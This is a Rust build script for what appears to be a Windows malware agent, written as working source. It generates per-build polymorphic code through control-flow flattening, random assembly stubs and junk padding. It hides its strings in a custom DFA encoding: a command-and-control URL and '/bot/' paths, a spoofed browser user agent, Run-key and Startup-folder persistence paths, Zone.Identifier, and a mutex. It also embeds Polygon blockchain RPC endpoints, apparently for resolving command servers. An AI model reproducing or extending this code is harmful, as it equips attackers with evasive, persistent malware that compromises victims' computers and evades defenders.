use std::env;
use std::fs;
use std::path::PathBuf;

fn sha256_first4(s: &str) -> u32 {
    let mut h: u32 = 0x811c9dc5;
    for b in s.as_bytes() {
        h ^= *b as u32;
        h = h.wrapping_mul(0x01000193);
    }
    if h == 0 { 0x51A3C70D } else { h }
}

fn oep_magic(seed: &str) -> u32 {
    // Must match tools/agent_morph.py _oep_magic: sha256(seed + ":oepmag")[:4] LE
    let mut bytes = seed.as_bytes().to_vec();
    bytes.extend_from_slice(b":oepmag");
    let digest = tiny_sha256(&bytes);
    let m = u32::from_le_bytes([digest[0], digest[1], digest[2], digest[3]]);
    if m == 0 { 0x51A3C70D } else { m }
}

fn tiny_sha256(msg: &[u8]) -> [u8; 32] {
    fn rotr(x: u32, n: u32) -> u32 {
        x.rotate_right(n)
    }
    const K: [u32; 64] = [
        0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
        0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
        0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
        0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
        0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
        0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
        0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
        0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
    ];
    let mut data = msg.to_vec();
    let bit_len = (msg.len() as u64) * 8;
    data.push(0x80);
    while (data.len() % 64) != 56 {
        data.push(0);
    }
    data.extend_from_slice(&bit_len.to_be_bytes());
    let mut h = [
        0x6a09e667u32, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19,
    ];
    for chunk in data.chunks(64) {
        let mut w = [0u32; 64];
        for i in 0..16 {
            w[i] = u32::from_be_bytes([chunk[i * 4], chunk[i * 4 + 1], chunk[i * 4 + 2], chunk[i * 4 + 3]]);
        }
        for i in 16..64 {
            let s0 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >> 3);
            let s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16].wrapping_add(s0).wrapping_add(w[i - 7]).wrapping_add(s1);
        }
        let mut a = h[0];
        let mut b = h[1];
        let mut c = h[2];
        let mut d = h[3];
        let mut e = h[4];
        let mut f = h[5];
        let mut g = h[6];
        let mut hh = h[7];
        for i in 0..64 {
            let s1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25);
            let ch = (e & f) ^ ((!e) & g);
            let t1 = hh.wrapping_add(s1).wrapping_add(ch).wrapping_add(K[i]).wrapping_add(w[i]);
            let s0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22);
            let maj = (a & b) ^ (a & c) ^ (b & c);
            let t2 = s0.wrapping_add(maj);
            hh = g;
            g = f;
            f = e;
            e = d.wrapping_add(t1);
            d = c;
            c = b;
            b = a;
            a = t1.wrapping_add(t2);
        }
        h[0] = h[0].wrapping_add(a);
        h[1] = h[1].wrapping_add(b);
        h[2] = h[2].wrapping_add(c);
        h[3] = h[3].wrapping_add(d);
        h[4] = h[4].wrapping_add(e);
        h[5] = h[5].wrapping_add(f);
        h[6] = h[6].wrapping_add(g);
        h[7] = h[7].wrapping_add(hh);
    }
    let mut out = [0u8; 32];
    for (i, v) in h.iter().enumerate() {
        out[i * 4..i * 4 + 4].copy_from_slice(&v.to_be_bytes());
    }
    out
}

fn write_cff(out: &PathBuf, seed: &str, seed32: u32) {
    let mut rng = if seed32 == 0 { 0x51A3C70D } else { seed32 };
    let n = 28 + (rng % 21) as usize;
    let mut order: Vec<u32> = (0..n as u32).collect();
    for i in (1..n).rev() {
        rng = rng.wrapping_mul(1103515245).wrapping_add(12345) & 0x7FFF_FFFF;
        let j = (rng as usize) % (i + 1);
        order.swap(i, j);
    }
    let style = ((rng >> 1) % 3) as u32;
    let fn_n = 8 + (rng % 7) as usize;
    let mut body = String::from("use std::sync::atomic::AtomicU32;\n");
    body.push_str("static CFF_VOL: AtomicU32 = AtomicU32::new(0);\n");
    for i in 0..fn_n {
        let k = sha256_first4(&format!("{seed}:cffn{i}"));
        let rot = 3 + (i % 11);
        let op = i % 5;
        body.push_str(&format!("#[inline(never)] fn cff_fn_{i}(mut x: u32) -> u32 {{\n"));
        match op {
            0 => body.push_str(&format!("    x ^= {k};\n")),
            1 => body.push_str(&format!("    x = x.wrapping_add({k});\n")),
            2 => body.push_str(&format!("    x = x.rotate_left({rot}) ^ {k};\n")),
            3 => body.push_str(&format!(
                "    if x & 1 != 0 {{ x = x.wrapping_add({k}); }} else {{ x ^= {}; }}\n",
                k ^ 0xA5A5A5A5
            )),
            _ => body.push_str(&format!("    x = (!x).wrapping_add({k});\n")),
        }
        body.push_str("    x\n}\n");
    }
    body.push_str("#[inline(never)] pub fn cff_mix(mut x: u32) -> u32 {\n");
    if style == 2 {
        let tab = order.iter().map(|v| v.to_string()).collect::<Vec<_>>().join(",");
        body.push_str(&format!("    const TAB: [u32; {n}] = [{tab}];\n    let mut p = 0u32;\n    for _ in 0..{n} {{\n        let s = TAB[p as usize];\n"));
        for i in 0..n {
            let st = order[i];
            let k = seed32.wrapping_add((i as u32).wrapping_mul(2654435761));
            let kw = if i == 0 { "        if" } else { "        else if" };
            body.push_str(&format!("{kw} s == {st} {{ x = x.wrapping_mul({k}).wrapping_add(s); }}\n"));
        }
        body.push_str(&format!("        p = (p + 1 + (x & 1)) % {n};\n    }}\n"));
    } else {
        body.push_str(&format!("    let mut s = {}u32;\n    for _ in 0..{n} {{\n", order[0]));
        if style == 0 {
            body.push_str("        match s {\n");
        }
        for i in 0..n {
            let st = order[i];
            let nx = order[(i + 1) % n];
            let k = seed32.wrapping_add((i as u32).wrapping_mul(2654435761));
            if style == 0 {
                body.push_str(&format!("            {st} => {{ x ^= {k}; s = {nx}; }}\n"));
            } else {
                let kw = if i == 0 { "        if" } else { "        else if" };
                body.push_str(&format!("{kw} s == {st} {{ x = x.rotate_left(5) ^ {k}; s = {nx}; }}\n"));
            }
        }
        if style == 0 {
            body.push_str(&format!("            _ => {{ s = {}; }}\n        }}\n", order[0]));
        } else {
            body.push_str(&format!("        else {{ s = {}; }}\n", order[0]));
        }
        body.push_str("    }\n");
    }
    for i in 0..fn_n {
        body.push_str(&format!("    x = cff_fn_{i}(x);\n"));
    }
    body.push_str("    x\n}\n");
    body.push_str(
        "#[inline(never)] pub fn cff_enter() {\n\
         let a = CFF_VOL.load(Ordering::Relaxed);\n\
         let b = cff_mix(a ^ crate::cfg::MORPH_SEED32);\n\
         let b = asm_step(b);\n\
         CFF_VOL.store(b, Ordering::Relaxed);\n\
         let _ = std::hint::black_box(b);\n\
         }\n",
    );
    fs::write(out.join("cff.rs"), body).expect("cff");
}

fn write_asm(out: &PathBuf, seed: &str, seed32: u32) {
    let n = 20 + (seed32 % 21) as usize;
    let mut gas = String::new();
    let mut decls = String::from("extern \"C\" {\n");
    let mut arms = String::new();
    for i in 0..n {
        let k = sha256_first4(&format!("{seed}:asm{i}")) & 0x7FFF_FFFF;
        let r = 1 + (i % 7);
        let mul = 1 + (i % 5) * 2;
        gas.push_str(&format!(
            ".globl asm_m{i}\n.def asm_m{i}; .scl 2; .type 32; .endef\nasm_m{i}:\n"
        ));
        match i % 6 {
            0 => gas.push_str(&format!("    movl %ecx, %eax\n    xorl ${k}, %eax\n    ret\n")),
            1 => gas.push_str(&format!("    movl %ecx, %eax\n    addl ${k}, %eax\n    ret\n")),
            2 => gas.push_str(&format!("    movl %ecx, %eax\n    roll ${r}, %eax\n    xorl ${k}, %eax\n    ret\n")),
            3 => gas.push_str(&format!("    xorl %eax, %eax\n    movl %ecx, %eax\n    leal {k}(%eax), %eax\n    ret\n")),
            4 => gas.push_str(&format!("    imull ${mul}, %ecx, %eax\n    addl ${k}, %eax\n    ret\n")),
            _ => gas.push_str(&format!("    movl %ecx, %eax\n    notl %eax\n    addl ${k}, %eax\n    ret\n")),
        }
        decls.push_str(&format!("    fn asm_m{i}(x: u32) -> u32;\n"));
        let kw = if i == 0 { "if" } else { "else if" };
        arms.push_str(&format!("    {kw} i == {i} {{ unsafe {{ asm_m{i}(x) }} }}\n"));
    }
    decls.push_str("}\n");
    let body = format!(
        "core::arch::global_asm!(r#\"\n{gas}\"#, options(att_syntax));\n{decls}\n#[inline(never)]\npub fn asm_step(x: u32) -> u32 {{\n    let i = (x as usize) % {n};\n{arms}    else {{ x }}\n}}\n"
    );
    fs::write(out.join("asm_morph.rs"), body).expect("asm");
}

fn write_junk(out: &PathBuf, seed: &str) {
    let n = 18 + (sha256_first4(&(seed.to_string() + ":junk")) % 17);
    let mut body = String::from("#[inline(never)] fn junk_mix(mut v: u32) -> u32 {\n");
    for i in 0..n {
        let k = sha256_first4(&format!("{seed}:j{i}"));
        body.push_str(&format!(
            "    v = v.wrapping_mul({k}).wrapping_add({});\n    v ^= v.rotate_left({});\n",
            k.wrapping_mul(17),
            3 + (i % 13)
        ));
    }
    body.push_str("    v\n}\n");
    let pad_n = 512 + (sha256_first4(&(seed.to_string() + ":pad")) % 1536) as usize;
    let mut pad = String::from("#[used]\nstatic JUNK_PAD: &[u8] = &[");
    for i in 0..pad_n {
        let b = sha256_first4(&format!("{seed}:p{i}")) as u8;
        if i > 0 {
            pad.push(',');
        }
        pad.push_str(&format!("{b}"));
    }
    pad.push_str("];\n");
    body.push_str(&pad);
    fs::write(out.join("morph_junk.rs"), body).expect("junk");
}

fn dfa_u32(x: &mut u32) -> u32 {
    *x ^= x.wrapping_shl(13);
    *x ^= *x >> 17;
    *x ^= x.wrapping_shl(5);
    *x
}

fn dfa_seed32(seed: &str, salt: u32) -> u32 {
    let msg = format!("{seed}:{salt}");
    let d = tiny_sha256(msg.as_bytes());
    let n = u32::from_be_bytes([d[0], d[1], d[2], d[3]]);
    if n == 0 { 1 } else { n }
}

struct DfaTab {
    next0: Vec<u16>,
    next1: Vec<u16>,
    out: Vec<u8>,
    tape: Vec<u8>,
    ns: u16,
    start: u16,
    len: u16,
    mix_a: u8,
    mix_b: u8,
}

fn dfa_encode(plain: &[u8], seed: &str, salt: u32) -> DfaTab {
    let mut rng = dfa_seed32(seed, salt);
    let mix_a = (dfa_u32(&mut rng) | 1) as u8;
    let mix_b = dfa_u32(&mut rng) as u8;
    let len = plain.len();
    if len == 0 {
        return DfaTab {
            next0: vec![0],
            next1: vec![0],
            out: vec![0],
            tape: vec![0],
            ns: 1,
            start: 0,
            len: 0,
            mix_a,
            mix_b,
        };
    }
    let mut decoy = (len / 2 + 6).clamp(12, 48);
    let mut ns = len + decoy;
    if ns > 65535 {
        ns = 65535;
        decoy = ns.saturating_sub(len);
        if decoy < 1 {
            decoy = 1;
            ns = (len + 1).min(65535);
        }
    }
    let mut order: Vec<usize> = (0..ns).collect();
    for i in (1..ns).rev() {
        let j = (dfa_u32(&mut rng) as usize) % (i + 1);
        order.swap(i, j);
    }
    let real = order[..len].to_vec();
    let mut decoys = order[len..].to_vec();
    if decoys.is_empty() {
        decoys.push(real[len - 1]);
    }
    let mut next0 = vec![0u16; ns];
    let mut next1 = vec![0u16; ns];
    let mut out = vec![0u8; ns];
    let mut tape = vec![0u8; (len + 7) / 8];
    let sink = decoys[0];
    let nd = decoys.len();
    for i in 0..len {
        let st = real[i];
        let nx = if i + 1 < len { real[i + 1] } else { sink };
        let bit = dfa_u32(&mut rng) & 1;
        tape[i / 8] |= (bit as u8) << (i & 7);
        let mut wrong = decoys[(dfa_u32(&mut rng) as usize) % nd];
        if wrong == nx && nd > 1 {
            wrong = decoys[(i + 1) % nd];
        }
        if bit != 0 {
            next1[st] = nx as u16;
            next0[st] = wrong as u16;
        } else {
            next0[st] = nx as u16;
            next1[st] = wrong as u16;
        }
        let mix = ((st as u32).wrapping_mul(mix_a as u32).wrapping_add(mix_b as u32)) as u8;
        out[st] = plain[i] ^ mix;
    }
    for st in decoys {
        next0[st] = (dfa_u32(&mut rng) as usize % ns) as u16;
        next1[st] = (dfa_u32(&mut rng) as usize % ns) as u16;
        out[st] = dfa_u32(&mut rng) as u8;
    }
    DfaTab {
        next0,
        next1,
        out,
        tape,
        ns: ns as u16,
        start: real[0] as u16,
        len: len as u16,
        mix_a,
        mix_b,
    }
}

fn dfa_decode(t: &DfaTab) -> Vec<u8> {
    if t.len == 0 {
        return Vec::new();
    }
    let mut st = t.start as usize;
    let mut o = Vec::with_capacity(t.len as usize);
    for i in 0..t.len as usize {
        if st >= t.ns as usize {
            break;
        }
        let mix = ((st as u32).wrapping_mul(t.mix_a as u32).wrapping_add(t.mix_b as u32)) as u8;
        o.push(t.out[st] ^ mix);
        let bit = (t.tape.get(i >> 3).copied().unwrap_or(0) >> (i & 7)) & 1;
        st = if bit != 0 { t.next1[st] as usize } else { t.next0[st] as usize };
    }
    o
}

fn u16_arr(v: &[u16]) -> String {
    v.iter().map(|x| x.to_string()).collect::<Vec<_>>().join(",")
}

fn u8_arr(v: &[u8]) -> String {
    v.iter().map(|x| x.to_string()).collect::<Vec<_>>().join(",")
}

fn emit_split(name: &str, plain: &str, seed: &str, salt_a: u32, salt_b: u32) -> (String, String) {
    if plain.len() < 28 {
        return (emit_dfa(name, plain, seed, salt_a), format!("dfa_dec(&{name})"));
    }
    let mut cut = plain.len() / 2;
    while cut > 0 && !plain.is_char_boundary(cut) {
        cut -= 1;
    }
    let recs = format!(
        "{}{}",
        emit_dfa(&format!("{name}A"), &plain[..cut], seed, salt_a),
        emit_dfa(&format!("{name}B"), &plain[cut..], seed, salt_b),
    );
    (recs, format!("dfa2(&{name}A, &{name}B)"))
}

fn emit_dfa(name: &str, plain: &str, seed: &str, salt: u32) -> String {
    let t = dfa_encode(plain.as_bytes(), seed, salt);
    let got = dfa_decode(&t);
    if got != plain.as_bytes() {
        panic!("dfa mismatch {name} salt={salt}");
    }
    format!(
        "const {name}: DfaRec = DfaRec {{ n0: &[{n0}], n1: &[{n1}], outv: &[{outv}], tape: &[{tape}], ns: {ns}, start: {start}, len: {len}, mix_a: {ma}, mix_b: {mb} }};\n",
        n0 = u16_arr(&t.next0),
        n1 = u16_arr(&t.next1),
        outv = u8_arr(&t.out),
        tape = u8_arr(&t.tape),
        ns = t.ns,
        start = t.start,
        len = t.len,
        ma = t.mix_a,
        mb = t.mix_b,
    )
}

fn csv_list(s: &str) -> Vec<String> {
    s.split(',')
        .map(|x| x.trim().trim_end_matches('/').to_string())
        .filter(|x| x.starts_with("https://") || x.starts_with("http://"))
        .collect()
}

fn main() {
    let out = PathBuf::from(env::var("OUT_DIR").unwrap());
    let sync = env::var("AGENT_SYNC_URL").unwrap_or_default();
    let tag = env::var("AGENT_BUILD_TAG").unwrap_or_default();
    let poll: u32 = env::var("AGENT_POLL_MS").ok().and_then(|s| s.parse().ok()).unwrap_or(2000);
    let max_output: usize = env::var("AGENT_MAX_OUTPUT").ok().and_then(|s| s.parse().ok()).unwrap_or(280000);
    let autostart = env::var("AGENT_AUTOSTART").ok().as_deref() == Some("1");
    let runtime_morph = env::var("AGENT_RUNTIME_MORPH").ok().as_deref() == Some("1");
    let seed = env::var("AGENT_MORPH_SEED").unwrap_or_else(|_| "1".into());
    let chain_on = env::var("AGENT_CHAIN_ON").ok().as_deref() == Some("1");
    let contract = env::var("AGENT_CHAIN_CONTRACT").unwrap_or_default();
    let inner = env::var("AGENT_CHAIN_INNER").unwrap_or_default();
    let rpcs = env::var("AGENT_CHAIN_RPC").unwrap_or_default();
    let selector = env::var("AGENT_CHAIN_SEL").unwrap_or_else(|_| "0x6d4ce63c".into());
    let path = env::var("AGENT_CHAIN_PATH").unwrap_or_default();
    let scheme = env::var("AGENT_CHAIN_SCHEME").unwrap_or_else(|_| "https".into());
    let magic = oep_magic(&seed);
    let seed32 = sha256_first4(&seed);
    let xor_k = ((seed32 >> 8) as u8) | 0x21;
    println!("cargo:rustc-cfg=agent_dfa");
    println!("cargo:rustc-link-arg=-Wl,--major-os-version,6");
    println!(
        "cargo:rustc-link-arg=-Wl,--minor-os-version,{}",
        1 + (seed32 % 3)
    );
    println!(
        "cargo:rustc-link-arg=-Wl,--major-image-version,{}",
        1 + (seed32 % 9)
    );
    println!(
        "cargo:rustc-link-arg=-Wl,--minor-image-version,{}",
        seed32 % 40
    );
    write_cff(&out, &seed, seed32);
    write_asm(&out, &seed, seed32);
    write_junk(&out, &seed);
    let mut rpc_list = csv_list(&rpcs);
    if rpc_list.is_empty() {
        rpc_list = vec![
            "https://1rpc.io/matic".into(),
            "https://polygon-bor-rpc.publicnode.com".into(),
            "https://polygon.drpc.org".into(),
            "https://polygon-rpc.com".into(),
            "https://rpc.ankr.com/polygon".into(),
            "https://polygon.llamarpc.com".into(),
        ];
    }
    let probe = dfa_encode(b"cfmd-dfa", &seed, 99);
    if dfa_decode(&probe) != b"cfmd-dfa" {
        panic!("dfa self-test failed");
    }
    let mut salt = 1u32;
    let mut next = || {
        let s = salt;
        salt += 1;
        s
    };
    let mut recs = String::new();
    let (sync_rec, sync_expr) = emit_split("D_SYNC", &sync, &seed, next(), next());
    recs.push_str(&sync_rec);
    recs.push_str(&emit_dfa("D_TAG", &tag, &seed, next()));
    recs.push_str(&emit_dfa("D_CONTRACT", &contract, &seed, next()));
    recs.push_str(&emit_dfa("D_INNER", &inner, &seed, next()));
    recs.push_str(&emit_dfa("D_SEL", &selector, &seed, next()));
    recs.push_str(&emit_dfa("D_PATH", &path, &seed, next()));
    recs.push_str(&emit_dfa("D_SCHEME", &scheme, &seed, next()));
    let (ua_rec, ua_expr) = emit_split(
        "D_UA",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        &seed,
        next(),
        next(),
    );
    recs.push_str(&ua_rec);
    let (form_rec, form_expr) = emit_split(
        "D_FORM",
        "Content-Type: application/x-www-form-urlencoded\r\nAccept-Encoding: identity\r\nConnection: Close\r\n",
        &seed,
        next(),
        next(),
    );
    recs.push_str(&form_rec);
    recs.push_str(&emit_dfa("D_HTTP", "http://", &seed, next()));
    recs.push_str(&emit_dfa("D_HTTPS", "https://", &seed, next()));
    recs.push_str(&emit_dfa("D_APPDATA", "LOCALAPPDATA", &seed, next()));
    let (run_rec, run_expr) = emit_split(
        "D_RUN",
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        &seed,
        next(),
        next(),
    );
    recs.push_str(&run_rec);
    recs.push_str(&emit_dfa("D_ZONE", "Zone.Identifier", &seed, next()));
    recs.push_str(&emit_dfa("D_LNK", ".lnk", &seed, next()));
    let (st_rec, st_expr) = emit_split(
        "D_STARTUP",
        "Microsoft\\Windows\\Start Menu\\Programs\\Startup",
        &seed,
        next(),
        next(),
    );
    recs.push_str(&st_rec);
    recs.push_str(&emit_dfa("D_BOT", "/bot/", &seed, next()));
    recs.push_str(&emit_dfa("D_STAIL", "/s", &seed, next()));
    recs.push_str(&emit_dfa("D_FAM_ORIG", &env::var("AGENT_FAMILY_ORIG").unwrap_or_default(), &seed, next()));
    recs.push_str(&emit_dfa("D_FAM_INT", &env::var("AGENT_FAMILY_INTERNAL").unwrap_or_default(), &seed, next()));
    recs.push_str(&emit_dfa("D_FAM_DIR", &env::var("AGENT_FAMILY_DIR").unwrap_or_default(), &seed, next()));
    let slot = format!("{:08x}", seed32 ^ 0x6D2B79F5);
    recs.push_str(&emit_dfa("D_SLOT", &slot, &seed, next()));
    let mutex = format!("Local\\{{{:08x}-{:04x}-{:04x}}}", seed32, (seed32 >> 8) & 0xffff, (seed32 >> 20) & 0xffff);
    recs.push_str(&emit_dfa("D_MUTEX", &mutex, &seed, next()));
    let hook_run = (seed32 & 1) == 0;
    let mut rpc_recs = String::new();
    let mut rpc_names = Vec::new();
    for (i, u) in rpc_list.iter().enumerate() {
        let name = format!("D_RPC{i}");
        let (rec, expr) = emit_split(&name, u, &seed, next(), next());
        rpc_recs.push_str(&rec);
        rpc_names.push(expr);
    }
    let rpc_refs = rpc_names.join(", ");
    let hide_fn = r#"
pub struct DfaRec {
    n0: &'static [u16],
    n1: &'static [u16],
    outv: &'static [u8],
    tape: &'static [u8],
    ns: u16,
    start: u16,
    len: u16,
    mix_a: u8,
    mix_b: u8,
}
#[inline(never)]
fn dfa_dec(t: &DfaRec) -> String {
    if t.len == 0 {
        return String::new();
    }
    let mut st = t.start as usize;
    let mut o = String::with_capacity(t.len as usize);
    for i in 0..t.len as usize {
        if st >= t.ns as usize {
            break;
        }
        let mix = ((st as u32).wrapping_mul(t.mix_a as u32).wrapping_add(t.mix_b as u32)) as u8;
        o.push((t.outv[st] ^ mix) as char);
        let bit = (t.tape.get(i >> 3).copied().unwrap_or(0) >> (i & 7)) & 1;
        st = if bit != 0 { t.n1[st] as usize } else { t.n0[st] as usize };
    }
    o
}
"#;
    let body = format!(
        "{hide_fn}\n\
         pub const POLL_MS: u32 = {poll};\n\
         pub const MAX_OUTPUT: usize = {max_output};\n\
         pub const AUTOSTART: bool = {autostart};\n\
         pub const RUNTIME_MORPH: bool = {runtime_morph};\n\
         pub const MORPH_SEED32: u32 = {seed32};\n\
         pub const OEP_MAGIC: u32 = {magic};\n\
         pub const CHAIN_ON: bool = {chain_on};\n\
         pub const XOR_K: u8 = {xor_k};\n\
         pub const HOOK_RUN: bool = {hook_run};\n\
         {recs}\
         {rpc_recs}\
         fn dfa2(a: &DfaRec, b: &DfaRec) -> String {{ let mut s = dfa_dec(a); s.push_str(&dfa_dec(b)); s }}\n\
         pub fn sync_url() -> String {{ {sync_expr} }}\n\
         pub fn build_tag() -> String {{ dfa_dec(&D_TAG) }}\n\
         pub fn chain_contract() -> String {{ dfa_dec(&D_CONTRACT) }}\n\
         pub fn chain_inner() -> String {{ dfa_dec(&D_INNER) }}\n\
         pub fn chain_selector() -> String {{ dfa_dec(&D_SEL) }}\n\
         pub fn chain_path() -> String {{ dfa_dec(&D_PATH) }}\n\
         pub fn chain_scheme() -> String {{ dfa_dec(&D_SCHEME) }}\n\
         pub fn chain_rpcs() -> Vec<String> {{ vec![{rpc_refs}] }}\n\
         pub fn hid_ua() -> String {{ {ua_expr} }}\n\
         pub fn hid_form() -> String {{ {form_expr} }}\n\
         pub fn hid_http() -> String {{ dfa_dec(&D_HTTP) }}\n\
         pub fn hid_https() -> String {{ dfa_dec(&D_HTTPS) }}\n\
         pub fn hid_appdata() -> String {{ dfa_dec(&D_APPDATA) }}\n\
         pub fn hid_run() -> String {{ {run_expr} }}\n\
         pub fn hid_zone() -> String {{ dfa_dec(&D_ZONE) }}\n\
         pub fn hid_lnk() -> String {{ dfa_dec(&D_LNK) }}\n\
         pub fn hid_startup() -> String {{ {st_expr} }}\n\
         pub fn hid_bot() -> String {{ dfa_dec(&D_BOT) }}\n\
         pub fn hid_stail() -> String {{ dfa_dec(&D_STAIL) }}\n\
         pub fn family_orig() -> String {{ dfa_dec(&D_FAM_ORIG) }}\n\
         pub fn family_internal() -> String {{ dfa_dec(&D_FAM_INT) }}\n\
         pub fn family_dir() -> String {{ dfa_dec(&D_FAM_DIR) }}\n\
         pub fn family_slot() -> String {{ dfa_dec(&D_SLOT) }}\n\
         pub fn hid_mutex() -> String {{ dfa_dec(&D_MUTEX) }}\n",
    );
    let fam_res = env::var("AGENT_FAMILY_RES").unwrap_or_default();
    if !fam_res.is_empty() && PathBuf::from(&fam_res).is_file() {
        println!("cargo:rustc-link-arg={fam_res}");
    }
    fs::write(out.join("baked.rs"), body).expect("write baked.rs");
    for k in [
        "AGENT_SYNC_URL",
        "AGENT_BUILD_TAG",
        "AGENT_POLL_MS",
        "AGENT_MAX_OUTPUT",
        "AGENT_AUTOSTART",
        "AGENT_RUNTIME_MORPH",
        "AGENT_MORPH_SEED",
        "AGENT_CHAIN_ON",
        "AGENT_CHAIN_CONTRACT",
        "AGENT_CHAIN_INNER",
        "AGENT_CHAIN_RPC",
        "AGENT_CHAIN_SEL",
        "AGENT_CHAIN_PATH",
        "AGENT_CHAIN_SCHEME",
        "AGENT_FAMILY_ORIG",
        "AGENT_FAMILY_INTERNAL",
        "AGENT_FAMILY_DIR",
        "AGENT_FAMILY_RES",
    ] {
        println!("cargo:rerun-if-env-changed={k}");
    }
}
